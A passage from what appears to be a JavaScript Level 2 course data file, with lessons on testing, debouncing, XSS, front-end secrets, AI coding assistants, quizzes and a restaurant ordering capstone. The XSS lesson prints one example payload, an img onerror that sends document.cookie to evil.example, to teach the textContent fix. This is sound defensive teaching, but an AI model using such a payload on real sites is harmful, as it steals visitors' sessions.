✔ orders under ₦10,000 pay ₦800 delivery
✔ orders of exactly ₦10,000 get free delivery
ℹ tests 2
ℹ pass 2
ℹ fail 0
\`\`\`

If someone changes \`>=\` to \`>\` by mistake, the second test fails at once, with the expected and actual values. **Node's test runner is built in** (Node 20+): nothing to install.

#### 2. Useful assertions

| Assertion | Checks |
|---|---|
| \`assert.equal(a, b)\` | \`a === b\` |
| \`assert.deepEqual(a, b)\` | Same structure and values (arrays, objects) |
| \`assert.ok(value)\` | The value is truthy |
| \`assert.throws(fn, /message/)\` | Calling \`fn\` throws a matching error |
| \`await assert.rejects(promise)\` | The promise rejects |

Use \`node:assert/strict\`, so comparisons are strict (\`===\`), as in your own code.

\`\`\`js
import { test } from 'node:test';
import assert from 'node:assert/strict';
import Basket from './Basket.js';

test('Basket adds quantities for the same dish', () => {
  const b = new Basket().add({ name: 'Zobo', price: 400 }, 2).add({ name: 'Zobo', price: 400 });
  assert.equal(b.subtotal, 1200);
  assert.equal(b.count, 1);
});

test('Basket rejects quantities below 1', () => {
  assert.throws(() => new Basket().add({ name: 'Zobo', price: 400 }, 0), /at least 1/);
});
\`\`\`

#### 3. What to test

![The testing pyramid: many fast unit tests of single functions at the bottom; fewer integration tests of modules working together in the middle; a few slow end-to-end tests that click through the real page at the top.](/lesson-images/javascript-level-2/test-pyramid.svg)

- **Unit tests** check one function or class. Fast, many, and the best place to start. Pure logic modules (Module 4) are easy to unit test because they don't need a page.
- **Integration tests** check modules working together, such as the basket plus the search plus formatting.
- **End-to-end tests** drive a real browser with tools such as Playwright. Valuable but slower; keep a few for the most important journeys, such as placing an order.

Focus tests on **rules that matter and edges where bugs hide**: exactly ₦10,000, an empty basket, zero and negative quantities, a search with spaces and capitals, a missing property.

#### 4. Arrange, act, assert

Most tests follow three steps:

1. **Arrange:** set up the data (a basket with two dishes).
2. **Act:** do the thing being tested (add a third).
3. **Assert:** check the result (the subtotal).

Give each test a **name that reads like a sentence** about the behaviour, so a failure explains itself: "orders of exactly ₦10,000 get free delivery".

#### 5. Testing with time and randomness

Code that uses the current time or random numbers is hard to test, because the answer changes. The trick: **pass them in** instead of reading them inside the function.

\`\`\`js
function isOpen(now, opens = '09:00', closes = '21:00') {
  const hhmm = now.toTimeString().slice(0, 5);
  return hhmm >= opens && hhmm < closes;
}

console.log(isOpen(new Date(2027, 0, 15, 8, 59))); // → false
console.log(isOpen(new Date(2027, 0, 15, 9, 0))); // → true
console.log(isOpen(new Date(2027, 0, 15, 21, 0))); // → false
\`\`\`

In the app you call \`isOpen(new Date())\`; in tests you pass exact moments, including the edges.

#### 6. Test first: red, green, refactor

![The red, green, refactor cycle: write a test for the new behaviour and watch it fail (red); write the simplest code that passes (green); tidy the code while the tests stay green (refactor); repeat.](/lesson-images/javascript-level-2/red-green.svg)

Writing the test **before** the code (test-driven development) forces you to decide exactly what "correct" means, and you know the test really can fail. You don't have to work this way all the time, but try it for rules like delivery fees and discounts. For bug fixes it's excellent: first write a test that reproduces the bug, then fix it, and that bug can never quietly return.

#### 7. Vitest

In Vite projects many teams use **Vitest**, which works almost the same way (\`import { test, expect } from 'vitest'\` and \`expect(deliveryFee(10000)).toBe(0)\`), with a watch mode that re-runs tests as you save. The ideas in this lesson apply to every test tool.

#### 8. Your turn

1. Write tests for \`searchMenu\` from Module 2: an empty search, mixed capitals, extra spaces, and no matches.
2. Write a failing test for a new rule: "Orders over ₦20,000 get 5% off the subtotal". Then make it pass.
3. Break your \`deliveryFee\` function on purpose, run the tests, and read the failure message.

#### 9. Learn more

- [Node.js: test runner](https://nodejs.org/api/test.html)
- [Node.js: assert](https://nodejs.org/api/assert.html)
- [Vitest: getting started](https://vitest.dev/guide/)`,
          lecture_notes: `#### Key points
- Automated tests run your code with known inputs and check the results in seconds.
- Node's built-in runner: import test from node:test, assert from node:assert/strict, run node --test.
- Many unit tests, some integration tests, a few end-to-end tests; test rules and edges.
- Arrange, act, assert; name tests as sentences; pass time and randomness in as arguments.
- Red, green, refactor; write a failing test before fixing a bug.

#### Words to know
- **Unit test:** a test of one function or class on its own.
- **Assertion:** a check that throws if a value isn't what was expected.
- **Regression:** an old bug that comes back; tests prevent it.`,
          duration_seconds: 2700,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_06_02',
          section_id: 'sec_j2_06',
          title: '6.2 Performance, security and working with AI',
          type: 'article',
          summary: 'Debounce and throttle, faster page updates, XSS and textContent, secrets, JSDoc types and AI coding assistants.',
          implementation_tip: 'Untrusted text goes in textContent, never innerHTML.',
          content: `### Performance, security and working with AI

The new search box works, but typing "jollof" sends six searches and the page stutters on cheap phones. A security-minded friend also spots that a dish review can run code in other people's browsers. This lesson fixes both, and covers how to use AI tools responsibly.

#### 1. Debouncing: wait until the user pauses

**Debouncing** delays a function until the events **stop** for a moment. For a search box: wait until the user hasn't typed for 300 ms, then search once.

\`\`\`js
function debounce(fn, ms) {
  let timer;
  return (...args) => {
    clearTimeout(timer);
    timer = setTimeout(() => fn(...args), ms);
  };
}

const searches = [];
const search = debounce((term) => searches.push(term), 50);
for (const term of ['j', 'jo', 'jol', 'joll', 'jollo', 'jollof']) search(term);
await new Promise((r) => setTimeout(r, 100));
console.log(searches); // → ['jollof']
\`\`\`

Six keystrokes, one search. Each call cancels the previous timer, and \`timer\` lives in a **closure** (Module 1), so each debounced function has its own.

**Throttling** is the cousin: run **at most once** every so often, for example once every 100 ms while the user scrolls or resizes the window. Debounce for "when they've finished"; throttle for "regularly while it's happening".

![Debounce versus throttle: with debounce, six quick keystrokes produce one search after the typing stops; with throttle, continuous scrolling triggers the handler at a steady rate, at most once every 100 milliseconds.](/lesson-images/javascript-level-2/debounce.svg)

#### 2. Faster page updates

Changing the page is the slowest thing most scripts do. Three habits help:

- **Build first, insert once.** Create elements in a \`DocumentFragment\` (or build an array of elements) and add them to the page in one go, instead of adding 50 items one at a time.
- **Don't read and write layout in a loop.** Reading \`offsetHeight\` right after changing styles forces the browser to recalculate the layout every time.
- **Measure before optimising.** The **Performance** panel in Chrome DevTools records what's slow. Guessing wastes time.

\`\`\`js
function renderMenu(list, dishes) {
  const fragment = document.createDocumentFragment();
  for (const dish of dishes) {
    const li = document.createElement('li');
    li.textContent = \`\${dish.name}: ₦\${dish.price}\`;
    fragment.append(li);
  }
  list.replaceChildren(fragment);
}
\`\`\`

#### 3. Cross-site scripting (XSS)

Mrs Adeyemi added customer reviews. Tolu shows them like this:

\`\`\`js
reviewBox.innerHTML = \`<p>\${review.text}</p>\`;
\`\`\`

A visitor submits this "review":

\`\`\`html
<img src="x" onerror="fetch('https://evil.example/steal?c=' + document.cookie)">
\`\`\`

\`innerHTML\` treats text as **HTML**, so the image fails to load, the \`onerror\` code runs, and it runs in **every visitor's browser** that views the review. It could steal login sessions, change prices on the page or redirect people. That's **cross-site scripting**, one of the most common web security problems.

![textContent versus innerHTML: textContent shows user input as plain text so a script tag appears harmlessly on screen; innerHTML treats it as HTML, so hidden code in the input runs in every visitor’s browser.](/lesson-images/javascript-level-2/xss.svg)

**The fix:** put user input on the page with \`textContent\` (or create elements and set their \`textContent\`), never \`innerHTML\`:

\`\`\`js
const p = document.createElement('p');
p.textContent = review.text;
reviewBox.replaceChildren(p);
\`\`\`

Now the attack appears as harmless text. Rules to remember:

- **Any text that came from a user, a URL or an API is untrusted.** Show it with \`textContent\`.
- Use \`innerHTML\` only with HTML **you wrote**, containing no outside data.
- Also dangerous with untrusted input: \`insertAdjacentHTML\`, \`document.write\`, \`eval\`, \`new Function\`, and setting \`href\` to a value that might start with \`javascript:\`.
- Frameworks such as React escape text automatically, which is one reason they're popular, but they also have "escape hatches" (\`dangerouslySetInnerHTML\`) with the same risk.
- Servers add a second layer with a **Content Security Policy** header that blocks unexpected scripts.

#### 4. Secrets don't belong in the front end

Everything sent to the browser can be read by anyone: press F12, open the **Sources** or **Network** panel, and it's there. That includes "hidden" variables and minified code. So:

- **Never put API keys, passwords or private tokens in front-end JavaScript**, even in \`.env\` files that a build tool copies into the page (Vite exposes any variable starting with \`VITE_\`).
- Calls that need a secret go through **your own server**, which keeps the key and calls the other service (see [Backend Basics](/courses/backend-basics-nodejs)).
- **Front-end checks are for convenience, not security.** Checking that a quantity is at least 1 in the browser is helpful, but anyone can send a request directly. The server must check everything again: prices, quantities and who is allowed to do what.

#### 5. Types: catching mistakes before running

**TypeScript** adds types to JavaScript, so editors catch mistakes like passing text where a number is expected. You can get much of the benefit in plain JavaScript with **JSDoc comments**, which VS Code understands:

\`\`\`js
// @ts-check

/**
 * @param {number} subtotal  Order subtotal in naira
 * @returns {number} Delivery fee in naira
 */
export function deliveryFee(subtotal) {
  return subtotal >= 10000 ? 0 : 800;
}

deliveryFee('9500'); // VS Code underlines this: a string is not a number
\`\`\`

When you're comfortable with Level 2, learning TypeScript is a natural next step; most large JavaScript projects use it.

#### 6. Working with AI coding assistants

AI tools are useful for JavaScript: explaining code, suggesting tests, finding bugs, writing first drafts. Use them like a fast junior colleague whose work you check:

- **You're responsible for every line you commit.** Read it, understand it, and test it.
- **Ask for tests too**, and check that they test the real rules, not just what the code happens to do.
- **Watch for the classic AI mistakes:** outdated APIs, packages that don't exist (Module 4), \`innerHTML\` with user input, missing \`res.ok\` checks, and secrets placed in front-end code.
- **Never paste secrets, customers' personal data or private company code** into a public AI tool unless your organisation allows it.
- **Use it to learn, not just to finish.** Ask *why* it chose an approach, and ask for the simpler version.

A good prompt gives context and constraints: *"Here is my Basket class (pasted). Write node:test unit tests for the delivery rule, including the ₦10,000 edge and an empty basket. Don't change the class."*

#### 7. Your turn

1. Add a debounced search box to your Chop Corner page and log how many searches run while typing.
2. Find every \`innerHTML\` in your project. Replace those that include any outside data with \`textContent\`.
3. Add \`// @ts-check\` and JSDoc types to \`format.js\`, and see what VS Code catches.

#### 8. Learn more

- [MDN: debounce](https://developer.mozilla.org/en-US/docs/Glossary/Debounce)
- [MDN: throttle](https://developer.mozilla.org/en-US/docs/Glossary/Throttle)
- [MDN: DocumentFragment](https://developer.mozilla.org/en-US/docs/Web/API/DocumentFragment)
- [MDN: textContent](https://developer.mozilla.org/en-US/docs/Web/API/Node/textContent)
- [MDN: innerHTML (security considerations)](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML)
- [OWASP: cross-site scripting prevention cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [TypeScript: JSDoc reference](https://www.typescriptlang.org/docs/handbook/jsdoc-supported-types.html)
- [TypeScript for JavaScript programmers](https://www.typescriptlang.org/docs/handbook/typescript-in-5-minutes.html)`,
          lecture_notes: `#### Key points
- Debounce waits for a pause (search boxes); throttle runs at most once per interval (scrolling).
- Build DOM changes in a fragment and insert once; measure with DevTools before optimising.
- Show untrusted text with textContent, never innerHTML: innerHTML with user input allows XSS.
- Anything sent to the browser is public: no secrets in front-end code; servers must re-check everything.
- JSDoc with // @ts-check catches type mistakes; check, test and understand all AI-written code.

#### Words to know
- **Debounce:** delay a function until events stop for a set time.
- **XSS (cross-site scripting):** an attack where injected code runs in other users' browsers.
- **Untrusted input:** any data from users, URLs or other systems.`,
          duration_seconds: 2700,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_06_03',
          section_id: 'sec_j2_06',
          title: '6.3 Module 6 quiz',
          type: 'quiz',
          summary: 'Check your understanding of testing, performance and security.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_41',
              lesson_id: 'les_j2_06_03',
              question: 'Which tests should you have the most of?',
              options: [
                'Unit tests',
                'End-to-end tests',
                'Manual click-through tests',
                'Load tests',
              ],
              position: 1,
            },
            {
              id: 'q_j2_42',
              lesson_id: 'les_j2_06_03',
              question: 'Which command runs Node’s built-in test runner?',
              options: [
                'npx prettier --test',
                'node --check',
                'npm install test',
                'node --test',
              ],
              position: 2,
            },
            {
              id: 'q_j2_43',
              lesson_id: 'les_j2_06_03',
              question: 'How do you make isOpen() easy to test?',
              options: [
                'Call new Date() inside the function itself',
                'Only run the test at exactly 09:00 each day',
                'Make the opening hours a global variable',
                'Pass the current time in as an argument',
              ],
              position: 3,
            },
            {
              id: 'q_j2_44',
              lesson_id: 'les_j2_06_03',
              question: 'What should you do first when fixing a bug, in test-first style?',
              options: [
                'Delete the related tests so they stop failing',
                'Turn off ESLint so it stops reporting problems',
                'Write a test that reproduces it and fails',
                'Rewrite the whole module from the beginning',
              ],
              position: 4,
            },
            {
              id: 'q_j2_45',
              lesson_id: 'les_j2_06_03',
              question: 'A search box should search once the user stops typing. Which technique fits?',
              options: [
                'Promise.race',
                'A Web Worker',
                'Debounce',
                'Throttle',
              ],
              position: 5,
            },
            {
              id: 'q_j2_46',
              lesson_id: 'les_j2_06_03',
              question: 'Why is reviewBox.innerHTML = review.text dangerous?',
              options: [
                'It removes the review and any of the replies posted underneath it',
                'Code hidden in the review could run in every visitor’s browser',
                'innerHTML only works for numbers, so text reviews always break it',
                'It makes every review on the page load far more slowly than normal',
              ],
              position: 6,
            },
            {
              id: 'q_j2_47',
              lesson_id: 'les_j2_06_03',
              question: 'Where should a secret API key used by your app live?',
              options: [
                'On your own server, never in front-end code',
                'In a hidden variable inside main.js',
                'In minified JavaScript, where it is unreadable',
                'In a VITE_ environment variable in the app',
              ],
              position: 7,
            },
            {
              id: 'q_j2_48',
              lesson_id: 'les_j2_06_03',
              question: 'What is the right attitude to AI-written code?',
              options: [
                'Never use AI tools for any coding work at all',
                'Read, understand and test it before committing',
                'Commit it unchanged, because AI is always right',
                'Only check it carefully if it looks unusually long',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_07',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 7: Capstone and final test',
      position: 8,
      lessons: [
        {
          id: 'les_j2_07_01',
          section_id: 'sec_j2_07',
          title: '7.1 Capstone: Chop Corner ordering app, version 2',
          type: 'article',
          summary: 'Plan the modules, write the logic and tests, load data safely, build the page, and finish with a checklist.',
          implementation_tip: 'Write the test cases as tests before building the page.',
          content: `### Capstone: Chop Corner ordering app, version 2

Time to put everything together. Mrs Adeyemi's requests for version 2:

1. A **search box** that filters the menu as you type, without stuttering.
2. **Category tabs**: All, Mains, Sides, Drinks.
3. A **basket that's never wrong**: quantities, removing items, ₦800 delivery, free from ₦10,000, nothing charged for an empty basket.
4. **Prices shown properly** in naira.
5. An **"Open" or "Closed"** label, using 09:00 to 21:00.
6. Menu and stock loaded **in parallel**, with a clear message if loading fails or takes more than 5 seconds.
7. **Reviews shown safely.**
8. **Tests** for every rule.

#### 1. Plan the modules

![The capstone project structure: index.html loads main.js; main.js uses ui.js; ui.js uses logic modules Basket.js, menu.js (search and categories), format.js and hours.js, plus api.js for loading data; each logic module has a test file.](/lesson-images/javascript-level-2/capstone-tree.svg)

Set up a **Vite Vanilla JavaScript** project (Module 4) with ESLint and Prettier, and add \`"test": "node --test"\` to \`package.json\`.

#### 2. The logic modules

**format.js**

\`\`\`js
const naira = new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN', maximumFractionDigits: 0 });
export const money = (amount) => naira.format(amount);
\`\`\`

**menu.js**: search and categories, as pure functions:

\`\`\`js
export function searchMenu(items, text) {
  const term = text.trim().toLowerCase();
  return term === '' ? items : items.filter((d) => d.name.toLowerCase().includes(term));
}

export function byCategory(items, category) {
  return category === 'All' ? items : items.filter((d) => d.category === category);
}

export const categories = (items) => ['All', ...new Set(items.map((d) => d.category))];
\`\`\`

**hours.js**: time passed in, so it's testable (Module 6):

\`\`\`js
export function isOpen(now, opens = '09:00', closes = '21:00') {
  const hhmm = now.toTimeString().slice(0, 5);
  return hhmm >= opens && hhmm < closes;
}
\`\`\`

**Basket.js**: the class from Module 3, exported with \`export default class Basket\`.

#### 3. Check the logic before building the page

Run the rules together to confirm the numbers (this block runs in the IDE Sandbox):

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
class Basket {
  #items = new Map();
  static FREE_DELIVERY_FROM = 10000;
  static DELIVERY_FEE = 800;

  add(dish, qty = 1) {
    if (!Number.isInteger(qty) || qty < 1) throw new Error('Quantity must be a whole number of at least 1');
    const current = this.#items.get(dish.name);
    this.#items.set(dish.name, { ...dish, qty: (current?.qty ?? 0) + qty });
    return this;
  }

  remove(name) {
    this.#items.delete(name);
    return this;
  }

  get subtotal() {
    let sum = 0;
    for (const item of this.#items.values()) sum += item.price * item.qty;
    return sum;
  }

  get delivery() {
    if (this.#items.size === 0) return 0;
    return this.subtotal >= Basket.FREE_DELIVERY_FROM ? 0 : Basket.DELIVERY_FEE;
  }

  get total() {
    return this.subtotal + this.delivery;
  }

  get count() {
    return this.#items.size;
  }
}
const searchMenu = (items, text) => {
  const term = text.trim().toLowerCase();
  return term === '' ? items : items.filter((d) => d.name.toLowerCase().includes(term));
};
const categories = (items) => ['All', ...new Set(items.map((d) => d.category))];
const money = (n) => new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN', maximumFractionDigits: 0 }).format(n);

console.log(categories(menu)); // → ['All', 'Mains', 'Sides', 'Drinks']
console.log(searchMenu(menu, '  RICE').length); // → 2

const order = new Basket().add(menu[0], 2).add(menu[5], 3);
console.log(money(order.subtotal), money(order.delivery), money(order.total)); // → ₦4,200 ₦800 ₦5,000

const party = new Basket().add(menu[2], 5);
console.log(money(party.total)); // → ₦10,000
console.log(new Basket().total); // → 0
\`\`\`

#### 4. Test cases your code must pass

| Case | Expected |
|---|---|
| 2 × Jollof rice + 3 × Zobo | Subtotal ₦4,200, delivery ₦800, total ₦5,000 |
| 5 × Chicken | Subtotal ₦10,000, delivery ₦0, total ₦10,000 |
| 4 × Fried rice + 1 × Chapman | Subtotal ₦7,300, delivery ₦800, total ₦8,100 |
| Empty basket | Total ₦0 (no delivery charge) |
| Add quantity 0 or 1.5 | Error: "Quantity must be a whole number of at least 1" |
| Search "  RICE" | Jollof rice and Fried rice |
| Search "pizza" | No results, with a friendly "No dishes match" message |
| Category "Drinks" | Zobo and Chapman |
| 08:59 / 09:00 / 20:59 / 21:00 | Closed / Open / Open / Closed |

Write each row as a test in \`Basket.test.js\`, \`menu.test.js\` or \`hours.test.js\` **before** wiring up the page.

#### 5. Loading data: api.js

\`\`\`js
async function getJson(url) {
  const res = await fetch(url, { signal: AbortSignal.timeout(5000) });
  if (!res.ok) throw new Error(\`HTTP \${res.status}\`);
  return res.json();
}

export async function loadAll() {
  const [menu, stock] = await Promise.all([getJson('/menu.json'), getJson('/stock.json')]);
  return { menu, stock };
}
\`\`\`

Put \`menu.json\` and \`stock.json\` in Vite's \`public\` folder to practise. In \`ui.js\`, show "Loading…" first; on a \`TimeoutError\` show "This is taking too long. Check your connection and try again", with a **Try again** button.

#### 6. The page: ui.js

Your \`ui.js\` should:

- render category tabs from \`categories(menu)\` and the filtered menu with \`textContent\` and a fragment;
- connect the search box with **\`debounce\`** (300 ms);
- update the basket panel by calling \`Basket\` methods and showing \`money(...)\`;
- show **Open** or **Closed** from \`isOpen(new Date())\`;
- show reviews with \`textContent\` only;
- disable the "Add" button for dishes whose stock is 0.

#### 7. Finishing checklist

- [ ] \`npm test\` passes, with a test for every row of the table.
- [ ] \`npx eslint .\` reports no problems; Prettier has formatted every file.
- [ ] No \`innerHTML\` with outside data anywhere; no secrets in the code.
- [ ] Only \`ui.js\` uses \`document\`.
- [ ] Turning off the network (DevTools, Network panel, **Offline**) shows a helpful message, not an endless spinner.
- [ ] \`npm run build\` succeeds; the \`dist\` folder works when served.
- [ ] Committed to Git with a clear message, and pushed to GitHub (see [Git, GitHub and Teamwork](/courses/git-github-and-teamwork)).

#### 8. Going further

- Save the basket in \`localStorage\` (as JSON) so it survives a refresh, with a \`Basket.fromJSON\` static method.
- Add a "Large portion" option using the composition helpers from Module 3.
- Rebuild the page in [React for Beginners](/courses/react-for-beginners), reusing \`Basket.js\`, \`menu.js\`, \`format.js\` and \`hours.js\` unchanged. If you kept them free of \`document\`, that's the payoff.`,
          lecture_notes: `#### Key points
- Plan modules first: pure logic modules plus one ui.js that touches the page.
- Write the test cases as tests before wiring up the page.
- Load data in parallel with Promise.all, with a 5-second timeout and res.ok checks.
- Debounce the search, render with textContent and fragments, never innerHTML with outside data.
- Finish with tests, lint, formatting, an offline check, a build, and a Git commit.

#### Words to know
- **Capstone:** a final project that combines everything in a course.
- **Entry file:** the first module that loads and starts the app (main.js).
- **Pure function:** a function whose result depends only on its inputs, with no side effects.`,
          duration_seconds: 9000,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_07_02',
          section_id: 'sec_j2_07',
          title: '7.2 Review and final test preparation',
          type: 'article',
          summary: 'The big picture, quick reference, common mistakes and how to prepare.',
          implementation_tip: 'Retake any quiz where you scored less than full marks.',
          content: `### Review and final test preparation

You've taken JavaScript from beginner scripts to an organised, tested, fast and safe app. This lesson pulls the course together before the final test.

#### 1. The big picture

![The course in six steps: modern syntax and closures; data with reduce, Map, Set and Intl; classes and composition; modules and tools; async in depth; then quality: tests, performance and security.](/lesson-images/javascript-level-2/big-picture.svg)

#### 2. Quick reference

| Topic | Remember |
|---|---|
| Destructuring | \`const { name, price = 0 } = dish;\` \`const [first, ...rest] = list;\` |
| Spread and rest | Spread gives values (\`[...a, ...b]\`, \`{ ...obj, x: 1 }\`); rest receives them (\`(...args)\`) |
| Copying | Spread is shallow; \`structuredClone\` is deep |
| Closures | Inner functions remember outer variables: counters, \`once\`, \`memoise\`, \`debounce\` |
| \`this\` | Set by how a normal function is called; arrows borrow it; \`bind\` fixes it |
| \`reduce\` | \`arr.reduce((acc, x) => …, start)\`: always give the start value |
| Sorting | \`toSorted((a, b) => a.price - b.price)\`; \`localeCompare\` for text |
| Map and Set | Map for lookups by key; Set for unique values |
| Money and dates | Whole kobo or cents; \`Intl.NumberFormat\`; months start at 0 |
| Classes | \`#private\` fields, getters, \`static\`; favour composition over deep inheritance |
| Modules | \`export\` / \`import\`; \`type="module"\`; logic modules never touch \`document\` |
| Tools | npm, \`package-lock.json\`, semver, Vite, ESLint, Prettier, \`npm audit\` |
| Event loop | Current code → all microtasks → redraw → one task |
| Async | \`Promise.all\`, \`allSettled\`, \`AbortSignal.timeout\`, \`AbortController\`, backoff, check \`res.ok\` |
| Testing | \`node --test\`, \`assert/strict\`, arrange–act–assert, test the edges |
| Safety | \`textContent\` for untrusted text; no secrets in the browser; servers re-check |

#### 3. Common mistakes

1. **\`sort()\` without a comparator** on numbers, and forgetting it changes the original array.
2. **Shallow copies** of nested data, then wondering why the original changed.
3. **Losing \`this\`** by passing a method as a callback.
4. **\`reduce\` without a starting value.**
5. **Awaiting independent requests one by one** instead of \`Promise.all\`.
6. **Assuming \`fetch\` rejects on 404 or 500.**
7. **\`innerHTML\` with user input.**
8. **API keys in front-end code**, or trusting browser-side checks for security.
9. **Floating-point money**, and month numbers off by one.
10. **Installing packages without checking them**, especially ones suggested by AI.

#### 4. How to prepare

- Retake each module quiz and read the explanation for anything you got wrong.
- Re-run the ordering puzzles in Module 5 and explain each line's position aloud.
- Run your capstone tests, and change one rule on purpose to watch a test fail.
- The final test has **30 questions** in **45 minutes**, and you need **70%** to pass. Questions are about understanding and predicting what code does, not memorising.

#### 5. What next?

- [React for Beginners](/courses/react-for-beginners): build interfaces from components, reusing your logic modules.
- [Backend Basics: APIs and Databases with Node.js](/courses/backend-basics-nodejs): build the server your page talks to.
- **TypeScript**: types for large projects, building on the JSDoc habit.
- The [Full-Stack Developer](/career-paths/full-stack-developer) and [Web Developer](/career-paths/web-developer-ai) career paths.

Good luck with the final test.`,
          lecture_notes: `#### Key points
- Level 2 covered modern syntax, data handling, classes, modules and tools, async in depth, testing, performance and security.
- Review the quick reference and the ten common mistakes.
- Final test: 30 questions, 45 minutes, 70% to pass.
- Next steps: React, Backend Basics, TypeScript and the developer career paths.

#### Words to know
- **Refactor:** improve code's structure without changing what it does.
- **Edge case:** an input at the limit of a rule, where bugs often hide.
- **Toolchain:** the tools used to write, check, test and build code.`,
          duration_seconds: 1500,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
      ],
    },
  ],
};
